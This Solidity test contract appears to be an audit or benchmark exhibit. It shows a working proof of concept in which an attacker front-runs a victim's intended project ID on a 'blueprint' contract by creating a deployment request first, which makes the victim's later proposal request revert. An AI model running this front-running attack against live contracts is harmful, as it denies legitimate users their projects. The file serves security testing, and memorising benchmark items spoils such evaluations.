// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L08_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Probe before: victim legitimately creates a project + proposal request
        bytes32 pidBefore = keccak256("victim-before");
        bytes memory dataBefore = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            pidBefore, "proposal", "url"
        );
        vm.prank(victim);
        bool okBefore = _probe("createProject", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker front-runs the victim's intended projectId by creating
        // a deployment request directly, bypassing the proposal stage entirely.
        bytes32 pidVictim = keccak256("victim-project");
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(pidVictim, "proposal", "url");

        // Probe after: victim's fresh project+proposal creation for that same
        // intended projectId now reverts ("projectId already exists").
        bytes memory dataAfter = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            pidVictim, "proposal", "url"
        );
        vm.prank(victim);
        bool okAfter = _probe("createProject", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should fail");

        // Control: a different fresh projectId still works for the victim,
        // proving the block is caused specifically by the attacker's front-run.
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(
            keccak256("victim-control"), "proposal", "url"
        );
    }
}

